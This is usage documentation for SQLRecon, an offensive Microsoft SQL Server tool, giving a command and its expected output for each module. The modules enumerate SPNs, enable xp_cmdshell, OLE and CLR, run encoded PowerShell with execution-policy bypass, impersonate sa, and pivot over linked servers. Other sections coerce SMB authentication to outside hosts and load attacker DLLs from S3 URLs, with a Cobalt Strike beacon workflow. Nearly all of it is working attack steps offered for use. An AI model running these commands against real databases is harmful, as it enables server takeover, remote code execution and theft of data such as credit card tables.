# Enumeration

## Enumerating Active Directory for MSSQL SPNs 
`SQLRecon.exe -e domain`

Expected output:
```
Looking for MSSQL SPNs... 1 found.

ComputerName:  sql-1.testlab.local
Instance:      sql-1.testlab.local:1433
AccountSid:    S-1-5-21-2069981338-4065946598-1978351842-1104
AccountName:   mssql_svc
AccountCn:     MS SQL Service
Service:       MSSQLSvc
SPN:           MSSQLSvc/sql-1.testlab.local:1433
LastLogon:     12/01/0423 14:20:24
```

## Enumerating Active Directory for MSSQL SPNs with FQDN
`SQLRecon.exe -e domain -d testlab.local`

Expected output:
```
Looking for MSSQL SPNs... 1 found.

ComputerName:  sql-1.testlab.local
Instance:      sql-1.testlab.local:1433
AccountSid:    S-1-5-21-2069981338-4065946598-1978351842-1104
AccountName:   mssql_svc
AccountCn:     MS SQL Service
Service:       MSSQLSvc
SPN:           MSSQLSvc/sql-1.testlab.local:1433
LastLogon:     12/01/0423 14:20:24
```
# Authentication
## Using Windows credentials
`SQLRecon.exe -a Windows -s SQL01 -d AdventureWorksLT2019 -m whoami`

Expected output:
```
[+] Logged in as:
LAB\jsmith

[+] Mapped to the user:
guest

[+] Roles:
User is a member of public role
User is NOT a member of testing-roles-123 role
User is NOT a member of db_owner role
User is NOT a member of db_accessadmin role
User is NOT a member of db_securityadmin role
User is NOT a member of db_ddladmin role
User is NOT a member of db_backupoperator role
User is NOT a member of db_datareader role
User is NOT a member of db_datawriter role
User is NOT a member of db_denydatareader role
User is NOT a member of db_denydatawriter role
User is NOT a member of sysadmin role
User is NOT a member of setupadmin role
User is NOT a member of serveradmin role
User is NOT a member of securityadmin role
User is NOT a member of processadmin role
User is NOT a member of diskadmin role
User is NOT a member of dbcreator role
User is NOT a member of bulkadmin role
```

## Using Local credentials
`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m whoami`

Expected output:
```
[+] Logged in as: 

sa
```

## Using Azure AD credentials
`SQLRecon.exe -a azure -s azure.domain.com -d master -r domain.com -u skawa -p Password123 -m whoami`

Expected output:
```
[+] Logged in as: 

skawa@domain.com
```

# Using Standard Modules
## info

`SQLRecon.exe -a Windows -s SQL01 -d master -m info`

Expected output:
```
ComputerName:           SQL01\SQLEXPRESS
DomainName:             LAB
ServicePid:             2468
ServiceName:            MSSQL$SQLEXPRESS
ServiceAccount:         LocalSystem
AuthenticationMode:     Windows and SQL Server Authentication
ForcedEncryption:       0
Clustered:              No
SqlServerVersionNumber: 15.0.2095.3
SqlServerMajorVersion:  2019
SqlServerEdition:       Express Edition (64-bit)
SqlServerServicePack:   RTM
OsArchitecture:         X64
OsMachineType:          ServerNT
OsVersion:              Windows Server 2019 Standard
OsVersionNumber:        2019
CurrentLogin:           sa
IsSysAdmin:             Yes
ActiveSessions:         1
```

## users

`SQLRecon.exe -a Windows -s sql01 -m users`

Expected output:
```
[+] Users in the master database on sql01:

username | create_date | modify_date | type | authentication_type | 
--------------------------------------------------------------------
dbo | 4/8/2003 9:10:19 AM | 4/8/2003 9:10:19 AM | SQL_USER | INSTANCE | 
guest | 4/8/2003 9:10:19 AM | 4/8/2003 9:10:19 AM | SQL_USER | NONE |
```

## query

`SQLRecon.exe -a Windows -s SQL01 -d master -m query -o "select @@version;"`

Expected output:
```
[+] Executing: select @@version; on sql01:

column0 |
----------
Microsoft SQL Server 2019 (RTM) - 15.0.2000.5 (X64)
        Sep 24 2019 13:48:23
        Copyright (C) 2019 Microsoft Corporation
        Express Edition (64-bit) on Windows Server 2019 Standard 10.0 <X64> (Build 17763: ) (Hypervisor)
 |
```

## whoami

`SQLRecon.exe -a Windows -s SQL01 -d master -m whoami`

Expected output:
```
[+] Logged in as:
LAB\jsmith

[+] Mapped to the user:
guest

[+] Roles:
User is a member of public role
User is NOT a member of testing-roles-123 role
User is NOT a member of db_owner role
User is NOT a member of db_accessadmin role
User is NOT a member of db_securityadmin role
User is NOT a member of db_ddladmin role
User is NOT a member of db_backupoperator role
User is NOT a member of db_datareader role
User is NOT a member of db_datawriter role
User is NOT a member of db_denydatareader role
User is NOT a member of db_denydatawriter role
User is NOT a member of sysadmin role
User is NOT a member of setupadmin role
User is NOT a member of serveradmin role
User is NOT a member of securityadmin role
User is NOT a member of processadmin role
User is NOT a member of diskadmin role
User is NOT a member of dbcreator role
User is NOT a member of bulkadmin role
```

## databases

`SQLRecon.exe -a Windows -s SQL01 -d master -m databases`

Expected output:
```
[+] Databases in sql01:

dbid | name | crdate | filename |
----------------------------------
1 | master | 4/8/2003 9:13:36 AM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\master.mdf |
2 | tempdb | 3/23/2022 1:36:01 PM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\tempdb.mdf |
3 | model | 4/8/2003 9:13:36 AM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\model.mdf |
4 | msdb | 9/24/2019 2:21:42 PM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\MSDBData.mdf |
5 | AdventureWorksLT2019 | 3/17/2022 1:45:04 PM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\AdventureWorksLT2012.mdf |
```

## tables

Ensure that you set the `-o` parameter to the database you want retrieve tables from.

`SQLRecon.exe -a Windows -s SQL01 -d master -m tables -o AdventureWorksLT2019`

Expected output:
```
[+] Tables in AdventureWorksLT2019:

TABLE_CATALOG | TABLE_SCHEMA | TABLE_NAME | TABLE_TYPE |
---------------------------------------------------------
AdventureWorksLT2019 | dbo | ErrorLog | BASE TABLE |
AdventureWorksLT2019 | dbo | BuildVersion | BASE TABLE |
AdventureWorksLT2019 | SalesLT | Address | BASE TABLE |
AdventureWorksLT2019 | SalesLT | Customer | BASE TABLE |
AdventureWorksLT2019 | SalesLT | CustomerAddress | BASE TABLE |
AdventureWorksLT2019 | SalesLT | Product | BASE TABLE |
<snipped>
```

## search

Ensure that you set the database parameter (-d) to the database you want to search.

`SQLRecon.exe -a Windows -s SQL01 -d AdventureWorksLT2019 -m search -o password`

Expected output:
```
[+] Searching for columns containing password in adventureworkslt2019:

table_name | column_name |
---------------------------
Customer | PasswordHash |
Customer | PasswordSalt |
```

## smb

`SQLRecon.exe -a Windows -s SQL01 -d master -m smb -o \\192.168.40.12\tmp`

Expected output:
```
[+] Sending SMB Request to: \\192.168.40.12\tmp
```

## enablexp

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m enablexp`

Expected output:
```
[+] Enabling xp_cmdshell on: sql02:

SUCCESS: Enabled xp_cmdshell
```

## disablexp

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m disablexp`

Expected output:
```
[+] Disabling xp_cmdshell on: sql02:

SUCCESS: Disabled xp_cmdshell
```

## xpcmd

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m xpcmd -o tasklist`

Expected output:
```

[+] Executing 'tasklist' on sql02:


output |
---------
 |
Image Name                     PID Session Name        Session#    Mem Usage |
========================= ======== ================ =========== ============ |
System Idle Process              0 Services                   0          8 K |
System                           4 Services                   0        152 K |
Registry                       104 Services                   0    109,152 K |
smss.exe                       288 Services                   0      1,252 K |
csrss.exe                      404 Services                   0      5,464 K |
wininit.exe                    508 Services                   0      7,056 K |
<snipped>
```


## enableole

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m enableole`

Expected output:
```
[+] Enabling Ole Automation Procedures on: sql02

SUCCESS: Enabled Ole Automation Procedures
```

## disableole

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m disableole`

Expected output:
```
[+] Disabling Ole Automation Procedures on: sql02

SUCCESS: Disabled Ole Automation Procedures
```

## olecmd

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m olecmd -o "powershell -exec bypass -nop -E SQBFAF..."`

Expected output:
```
[+] Executing 'powershell -exec bypass -nop -E SQBFAF...' on sql02

[+] Setting sp_oacreate to: IHzvUkXg

[+] Setting sp_oamethod to: MiXvobpH

[+] Successfully executed command. Destroyed sp_oamethod.
```

## enableclr

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m enableclr`

Expected output:
```
[+] Enabling CLR integration on: sql02

SUCCESS: Enabled CLR
```

## disableclr

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m disableclr`

Expected output:
```
[+] Disabling CLR integration on: sql02

SUCCESS: Disabled CLR
```

## clr

A custom .NET assembly can be supplied to SQLRecon in three ways:
- Local file path
- SMB file path
- HTTP/S URL

Please refer to [sql.cs](https://gist.github.com/skahwah/c92a8ce41f529f40c14715c91b8f90ce) or [hollow.cs](https://gist.github.com/skahwah/a585e176e4a5cf319b0c759637f5c410) to see how to build a custom DLL that is compatible with SQL CLR attacks.

### clr - File Path

If you are looking to supply the DLL using a local file path, please note that the DLL has to reside on the compromised host. For example, if you are using a C2 framework like Cobalt Strike, you will need to:
- Upload `hollow.dll` to the system you have a beacon on.
- Then use `inline-ExecuteAssembly` or `execute-assembly` to execute `SQLRecon`. The location of the DLL on disk should be passed into the `-o` flag.
- You can then delete the DLL after the command has run.

`SQLRecon.exe -a Local -s SQL02 -d master -u sa -p Password123 -m clr -o c:\temp\hollow.dll -f BaconTime`

Expected output:
```
[+] Performing CLR custom assembly attack on: sql02

[+] c:\temp\hollow.dll is 6656 bytes, this will take a minute ...

[+] SUCCESS: Added SHA-512 hash for c:\temp\hollow.dll to sp_add_trusted_assembly.

[+] Loading DLL into stored procedure 'BaconTime'

[+] SUCCESS: Added [ytgBQyLK].[StoredProcedures].[BaconTime]

[+] Executing DLL ...

[+] Cleaning up. Deleting DLL, stored procedure and hash from sp_add_trusted_assembly.
```

### clr - HTTP/S URL

You can also supply the location of a DLL to `SQLRecon` via a HTTP or HTTPS link. In the example below, I've uploaded `sql.dll` to an AWS S3 bucket and created a temporary pre-signed URL. 

`SQLRecon.exe -a Windows -s SQL02 -m clr -o https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e -f CustomFunctionName`

Expected output:
```
[+] Performing CLR custom assembly attack on: sql02

[+] Downloading DLL from: https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e

[+] DLL is 3584 bytes, this will take a minute ...

[+] SUCCESS: Added SHA-512 hash for https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e to sp_add_trusted_assembly.

[+] Loading DLL into stored procedure 'CustomFunctionName'

[+] SUCCESS: Added [LdutrHTo].[StoredProcedures].[CustomFunctionName]

[+] Executing DLL ...

[+] Cleaning up. Deleting DLL, stored procedure and hash from sp_add_trusted_assembly.
```

## agentstatus

`SQLRecon.exe -a Local -s SQL03 -u sa -p Password123 -d master -m agentstatus`

Expected output:
```
[+] SQL agent is running on: sql03

[+] Agent Jobs:

job_id | name | enabled | date_created | date_modified |
---------------------------------------------------------
0b2cc596-983a-44a4-85fd-722256c10242 | syspolicy_purge_history | 1 | 3/29/2022 2:24:59 PM | 3/29/2022 2:25:00 PM |
```

## agentcmd

`SQLRecon.exe -a Local -u sa -p Password123 -s SQL03 -d master -m agentcmd -o "powershell -exec bypass -nop -E SQBFAF..."`

Expected output:
```
[+] Executing 'powershell -exec bypass -nop -E SQBFAF...' on sql03:

[+] Setting job_name to: clKZyPng

[+] Setting step_name to: xfjStXtr

[+] Executing Job and waiting for 5 seconds ...

SUCCESS: Deleting job
```

## impersonate

`SQLRecon.exe -a Windows -s SQL02 -d master -m impersonate`

Expected output:
```
[+] Enumerating accounts that can be impersonated on sql02:


name |
-------
sa |
```

## links

`SQLRecon.exe -a Windows -s SQL02 -d master -m links`

Expected output:
```
[+] Additional Links on sql01:

name | provider | data_source |
--------------------------------
SQL02 | SQLNCLI | SQL02 |
```

# Using Impersonation Modules

## iwhoami

`SQLRecon.exe -a Windows -s SQL02 -d master -m iwhoami -i sa`

Expected output:
```
[+] Logged in as:
sa

[+] Mapped to the user:
dbo

[+] Roles:
User is a member of public role
User is NOT a member of db_owner role
User is NOT a member of db_accessadmin role
User is NOT a member of db_securityadmin role
User is NOT a member of db_ddladmin role
User is NOT a member of db_backupoperator role
User is NOT a member of db_datareader role
User is NOT a member of db_datawriter role
User is NOT a member of db_denydatareader role
User is NOT a member of db_denydatawriter role
User is a member of sysadmin role
User is a member of setupadmin role
User is a member of serveradmin role
User is a member of securityadmin role
User is a member of processadmin role
User is a member of diskadmin role
User is a member of dbcreator role
User is a member of bulkadmin role
```

## iusers

`SQLRecon.exe -a Windows -s sql02 -m iusers -i sa`

Expected output:
```
[+] Getting users in the master database on sql02 as sa:

username | create_date | modify_date | type | authentication_type | 
--------------------------------------------------------------------
##MS_AgentSigningCertificate## | 11/1/2022 11:32:19 AM | 11/1/2022 11:32:19 AM | CERTIFICATE_MAPPED_USER | NONE | 
##MS_PolicyEventProcessingLogin## | 11/1/2022 11:32:17 AM | 11/1/2022 11:32:17 AM | SQL_USER | INSTANCE | 
dbo | 4/8/2003 9:10:19 AM | 4/8/2003 9:10:19 AM | SQL_USER | INSTANCE | 
guest | 4/8/2003 9:10:19 AM | 4/8/2003 9:10:19 AM | SQL_USER | NONE |
```

## iquery

`SQLRecon.exe -a Windows -s SQL02 -d master -m iquery -i sa -o "select system_user;"`

Expected output:
```
[+] Executing select system_user; as sa on sql02:

column0 |
----------
sa |
```

## ienablexp

`SQLRecon.exe -a Windows -s SQL02 -d master -m ienablexp -i sa`

Expected output:
```
[+] Enabling xp_cmdshell as sa on sql02

SUCCESS: Enabled xp_cmdshell
```

## idisablexp

`SQLRecon.exe -a Windows -s SQL02 -d master -m idisablexp -i sa`

Expected output:
```
[+] Disabling xp_cmdshell as sa on sql02

SUCCESS: Disabled xp_cmdshell
```

## ixpcmd

`SQLRecon.exe -a Windows -s SQL02 -d master -m ixpcmd -i sa -o "powershell -nop -noexit ps"`

Expected output:
```
[+] Executing 'powershell -nop -noexit ps' as sa on sql02

output |
---------
 |
Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
     74       5     4324       3824       0.02   1116   0 cmd        
    133       9     6572      11112       0.00   5884   0 conhost    
    438      14     2464       5468       0.44    404   0 csrss      
    167      13     1668       4792       0.06    516   1 csrss      
    324      14     2820      11012       1.91   2356   2 csrss      
```

## ienableole

`SQLRecon.exe -a Windows -s SQL02 -d master -m ienableole -i sa`

Expected output:
```
[+] Enabling Ole Automation Procedures as sa on sql02

SUCCESS: Enabled Ole Automation Procedures
```

## idisableole

`SQLRecon.exe -a Windows -s SQL02 -d master -m idisableole -i sa`

Expected output:
```
[+] Disabling Ole Automation Procedures as sa on sql02

SUCCESS: Disabled Ole Automation Procedures
```

## iolecmd

`SQLRecon.exe -a Windows -s SQL02 -d master -m iolecmd -i sa -o "powershell -exec bypass -nop -E SQBFAF..."`

Expected output:
```
[+] Executing 'powershell -exec bypass -nop -E SQBFAF...' as sa on sql02

[+] Setting sp_oacreate to: JqPFVyiy

[+] Setting sp_oamethod to: uuPDWlYp

[+] Successfully executed command. Destroyed sp_oamethod.
```

## ienableclr

`SQLRecon.exe -a Windows -s SQL02 -d master -m ienableclr -i sa`

Expected output:
```
[+] Enabling CLR Integration as sa on sql02

SUCCESS: Enabled CLR
```

## idisableclr

`SQLRecon.exe -a Windows -s SQL02 -d master -m idisableclr -i sa`

Expected output:
```
[+] Disabling CLR Integration as sa on sql02

SUCCESS: Disabled CLR
```

## iclr

A custom .NET assembly can be supplied to SQLRecon in three ways:
- Local file path
- SMB file path
- HTTP/S URL

Please refer to [sql.cs](https://gist.github.com/skahwah/c92a8ce41f529f40c14715c91b8f90ce) or [hollow.cs](https://gist.github.com/skahwah/a585e176e4a5cf319b0c759637f5c410) to see how to build a custom DLL that is compatible with SQL CLR attacks.

### iclr - File Path

If you are looking to supply the DLL using a local file path, please note that the DLL has to reside on the compromised host. For example, if you are using a C2 framework like Cobalt Strike, you will need to:
- Upload `hollow.dll` to the system you have a beacon on.
- Then use `inline-ExecuteAssembly` or `execute-assembly` to execute `SQLRecon`. The location of the DLL on disk should be passed into the `-o` flag.
- You can then delete the DLL after the command has run.

`SQLRecon.exe -a Windows -s SQL02 -d master -m iclr -i sa -o c:\temp\hollow.dll -f BaconTime`

Expected output:
```
[+] Performing CLR custom assembly attack as sa on sql02

[+] c:\temp\hollow.dll is 6656 bytes, this will take a minute ...

[!] Hash already exists in sp_add_trusted_assembly. Deleting it before moving forward.

[+] SUCCESS: Added SHA-512 hash for c:\temp\hollow.dll to sp_add_trusted_assembly.

[+] Loading DLL into stored procedure 'BaconTime'

[+] SUCCESS: Added [iKlqQBCe].[StoredProcedures].[BaconTime]

[+] Executing DLL ...

[+] Cleaning up. Deleting DLL, stored procedure and hash from sp_add_trusted_assembly.
```
### iclr - HTTP/S URL

You can also supply the location of a DLL to `SQLRecon` via a HTTP or HTTPS link. In the example below, I've uploaded `sql.dll` to an AWS S3 bucket and created a temporary pre-signed URL. 

`SQLRecon.exe -a Windows -s SQL02 -m iclr -i sa -o https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e -f CustomFunctionName`

Expected output:
```
[+] Performing CLR custom assembly attack as sa on sql02

[+] Downloading DLL from: https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e

[+] DLL is 3584 bytes, this will take a minute ...

[+] SUCCESS: Added SHA-512 hash for https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e to sp_add_trusted_assembly.

[+] Loading DLL into stored procedure 'CustomFunctionName'

[+] SUCCESS: Added [LdutrHTo].[StoredProcedures].[CustomFunctionName]

[+] Executing DLL ...

[+] Cleaning up. Deleting DLL, stored procedure and hash from sp_add_trusted_assembly.
```

## iagentstatus

`SQLRecon.exe -a Windows -s SQL03 -d master -m iagentstatus -i sa`

Expected output:
```
[+] SQL agent is running on: sql03

[+] Agent Jobs:

job_id | name | enabled | date_created | date_modified |
---------------------------------------------------------
0b2cc596-983a-44a4-85fd-722256c10242 | syspolicy_purge_history | 1 | 3/29/2022 2:24:59 PM | 3/29/2022 2:25:00 PM |
```

## iagentcmd

`SQLRecon.exe -a Windows -s SQL03 -d master -m iagentcmd -o "powershell -exec bypass -nop -E SQBFAF..."`

Expected output:
```
[+] Executing 'powershell -exec bypass -nop -E SQBFAF...' as sa on sql03

[+] Setting job_name to: YJTgARgI

[+] Setting step_name to: kjSwcqxN

[+] Executing Job and waiting for 5 seconds ...

SUCCESS: Deleting job
```

# Using Linked SQL Server Modules

## lquery

`SQLRecon.exe -a Windows -s SQL01 -d master -m lquery -l SQL02 -o "SELECT @@SERVERNAME;"`

Expected output:
```
[+] Executing SELECT @@SERVERNAME; on SQL02 via sql01:

column0 |
----------
SQL02\SQLEXPRESS |
```

## lwhoami

`SQLRecon.exe -a Windows -s SQL01 -d master -m lwhoami -l SQL02`

Expected output:
```
[+] Determining user permissions on sql02 via sql01:

[+] Logged in as:
sa

[+] Mapped to the user:
dbo

[+] Roles:
User is a member of public role
User is NOT a member of db_owner role
User is NOT a member of db_accessadmin role
User is NOT a member of db_securityadmin role
User is NOT a member of db_ddladmin role
User is NOT a member of db_backupoperator role
User is NOT a member of db_datareader role
User is NOT a member of db_datawriter role
User is NOT a member of db_denydatareader role
User is NOT a member of db_denydatawriter role
User is a member of sysadmin role
User is a member of setupadmin role
User is a member of serveradmin role
User is a member of securityadmin role
User is a member of processadmin role
User is a member of diskadmin role
User is a member of dbcreator role
User is a member of bulkadmin role
```

## lusers
`SQLRecon.exe -a Windows -s sql01 -m lusers -l sql02`

Expected output:
```
[+] Users in the master database on sql02 via sql01: 

username | create_date | modify_date | type | authentication_type | 
--------------------------------------------------------------------
##MS_AgentSigningCertificate## | 11/1/2022 11:32:19 AM | 11/1/2022 11:32:19 AM | CERTIFICATE_MAPPED_USER | NONE | 
##MS_PolicyEventProcessingLogin## | 11/1/2022 11:32:17 AM | 11/1/2022 11:32:17 AM | SQL_USER | INSTANCE | 
dbo | 4/8/2003 9:10:19 AM | 4/8/2003 9:10:19 AM | SQL_USER | INSTANCE | 
guest | 4/8/2003 9:10:19 AM | 4/8/2003 9:10:19 AM | SQL_USER | NONE |
```

## ldatabases

`SQLRecon.exe -a Windows -s SQL01 -d master -m ldatabases -l SQL02`

Expected output:
```
[+] Databases on SQL02 via sql01:

dbid | name | crdate | filename |
----------------------------------
1 | master | 4/8/2003 9:13:36 AM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\master.mdf |
2 | tempdb | 3/23/2022 1:27:40 PM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\tempdb.mdf |
3 | model | 4/8/2003 9:13:36 AM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\model.mdf |
4 | msdb | 9/24/2019 2:21:42 PM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\MSDBData.mdf |
5 | SuperSecretDB | 3/17/2022 4:17:27 PM | C:\Program Files\Microsoft SQL Server\MSSQL15.SQLEXPRESS\MSSQL\DATA\SuperSecretDB.mdf |
```

## ltables

`SQLRecon.exe -a Windows -s SQL01 -d master -m ltables -l SQL02 -o SuperSecretDB`

Expected output:
```
[+] Tables in database SuperSecretDB on SQL02 via sql01:

TABLE_CATALOG | TABLE_SCHEMA | TABLE_NAME | TABLE_TYPE |
---------------------------------------------------------
SuperSecretDB | dbo | CreditCards | BASE TABLE |
```

## lsmb

`SQLRecon.exe -a Windows -s SQL01 -d master -m lsmb -o \\192.168.0.48\test -l SQL02`

Expected output:
```
[+] Sending SMB Request from SQL02 to \\192.168.0.48\test via sql01
```

## lenablerpc

`SQLRecon.exe -a Local -u sa -p Password123 -s SQL01 -d master -m lenablerpc -l SQL02`

Expected output:
```
[+] Enabling RPC on: SQL02

SUCCESS: Enabled RPC
```

## ldisablerpc

`SQLRecon.exe -a Local -u sa -p Password123 -s SQL01 -d master -m ldisablerpc -l SQL02`

Expected output:
```
[+] Disabling RPC on: SQL02

SUCCESS: Disabled RPC
```

## lenablexp

`SQLRecon.exe -a Windows -s SQL01 -d master -m lenablexp -l SQL02`

Expected output:
```
[+] Enabling xp_cmdshell on SQL02 via sql01:

SUCCESS: Enabled xp_cmdshell
```

## ldisablexp

`SQLRecon.exe -a Windows -s SQL01 -d master -m ldisablexp -l SQL02`

Expected output:
```
[+] Disabling xp_cmdshell on SQL02 via sql01:

SUCCESS: Disabled xp_cmdshell
```

## lxpcmd

`SQLRecon.exe -a Windows -s SQL01 -d master -m lxpcmd -l SQL02 -o "powershell -exec bypass -nop -E SQBFAF..."`

Expected output:
```
[+] Executing 'powershell -exec bypass -nop -E SQBFAF...' on SQL02 via sql01:

SUCCESS: Command Executed
```

## lenableole

`SQLRecon.exe -a Windows -s SQL01 -d master -m lenableole -l SQL02`

Expected output:
```
[+] Enabling OLE Automation Procedures on SQL02 via sql01:

SUCCESS: Enabled OLE Automation Procedures
```

## ldisableole

`SQLRecon.exe -a Windows -s SQL01 -d master -m ldisableole -l SQL02`

Expected output:
```
[+] Disabling OLE Automation Procedures on SQL02 via sql01:

SUCCESS: Disabled OLE Automation Procedures
```

## lolecmd

`SQLRecon.exe -a Windows -s SQL01 -d master -m lolecmd -l SQL02 -o "powershell -exec bypass -nop -E SQBFAF..."`

Expected output:
```
[+] Executing 'powershell -exec bypass -nop -E SQBFAF...' on SQL02 via sql01:

[+] Setting sp_oacreate to: GpWrjpkz

[+] Setting sp_oamethod to: rCgcRVJg

[+] Successfully executed command. Destroyed sp_oamethod.
```

## lenableclr

`SQLRecon.exe -a Windows -s SQL01 -d master -m lenableclr -l SQL02`

Expected output:
```
[+] Enabling CLR integration on SQL02 via sql01:

SUCCESS: Enabled CLR
```

## ldisableclr

`SQLRecon.exe -a Windows -s SQL01 -d master -m ldisableclr -l SQL02`

Expected output:
```
[+] Disabling CLR integration on SQL02 via sql01:

SUCCESS: Disabled CLR
```

## lclr

A custom .NET assembly can be supplied to SQLRecon in three ways:
- Local file path
- SMB file path
- HTTP/S URL

Please refer to [sql.cs](https://gist.github.com/skahwah/c92a8ce41f529f40c14715c91b8f90ce) or [hollow.cs](https://gist.github.com/skahwah/a585e176e4a5cf319b0c759637f5c410) to see how to build a custom DLL that is compatible with SQL CLR attacks.

### lclr - File Path

If you are looking to supply the DLL using a local file path, please note that the DLL has to reside on the compromised host. For example, if you are using a C2 framework like Cobalt Strike, you will need to:
- Upload `hollow.dll` to the system you have a beacon on.
- Then use `inline-ExecuteAssembly` or `execute-assembly` to execute `SQLRecon`. The location of the DLL on disk should be passed into the `-o` flag.
- You can then delete the DLL after the command has run.

`SQLRecon.exe -a Windows -s sql01 -m lclr -l sql02 -o C:\Users\jsmith\Desktop\sql.dll -f CustomFunctionName`

Expected output:
```
[+] Performing CLR custom assembly attack on sql02 via sql01:

[+] C:\Users\jsmith\Desktop\sql.dll is 3584 bytes, this will take a minute ...

[!] Hash already exists in sp_add_trusted_assembly. Deleting it before moving forward.

[+] SUCCESS: Added SHA-512 hash for C:\Users\jsmith\Desktop\sql.dll to sp_add_trusted_assembly.

[+] Loading DLL into stored procedure 'CustomFunctionName'

[+] SUCCESS: Added [TOvaOrnf].[StoredProcedures].[CustomFunctionName]

[+] Executing DLL ...

[+] Cleaning up. Deleting DLL, stored procedure and hash from sp_add_trusted_assembly.
```

### lclr - HTTP/S URL

You can also supply the location of a DLL to `SQLRecon` via a HTTP or HTTPS link. In the example below, I've uploaded `sql.dll` to an AWS S3 bucket and created a temporary pre-signed URL. 

SQLRecon.exe -a Windows -s sql01 -m lclr -l sql02 -o https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e -f CustomFunctionName`

Expected output:
```
[+] Performing CLR custom assembly attack on sql02 via sql01:

[+] Downloading DLL from: https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e

[+] DLL is 3584 bytes, this will take a minute ...

[+] SUCCESS: Added SHA-512 hash for https://temporary-bucket-uno.s3.us-east-1.amazonaws.com/sql.dll?response-content-disposition=inline&X-Amz-Security-Token=IQ<snipped>e41e to sp_add_trusted_assembly.

[+] Loading DLL into stored procedure 'CustomFunctionName'

[+] SUCCESS: Added [LdutrHTo].[StoredProcedures].[CustomFunctionName]

[+] Executing DLL ...

[+] Cleaning up. Deleting DLL, stored procedure and hash from sp_add_trusted_assembly.
```

## lagentstatus

`SQLRecon.exe -a Windows -s SQL02 -d master -m lagentstatus -l SQL03`

Expected output:
```
[+] Getting SQL agent status on sql03 via sql02:

[+] SQL agent is running on: sql03

[+] Agent Jobs: sql03

job_id | name | enabled | date_created | date_modified |
---------------------------------------------------------
0b2cc596-983a-44a4-85fd-722256c10242 | syspolicy_purge_history | 1 | 3/29/2022 2:24:59 PM | 3/29/2022 2:25:00 PM |
```

## lagentcmd
`SQLRecon.exe -a Windows -s sql02 -m lagentcmd -l sql03 -o "powershell -exec bypass -nop -E SQBFAF..."`

Expected output:
```
[+] Executing  'powershell -exec bypass -nop -E SQBFAF...' on sql03 via sql02

[+] Setting job_name to: VblHhxJN

[+] Setting step_name to: qrkpLLfM

[+] Executing Job and waiting for 5 seconds ...

SUCCESS: Deleting job
```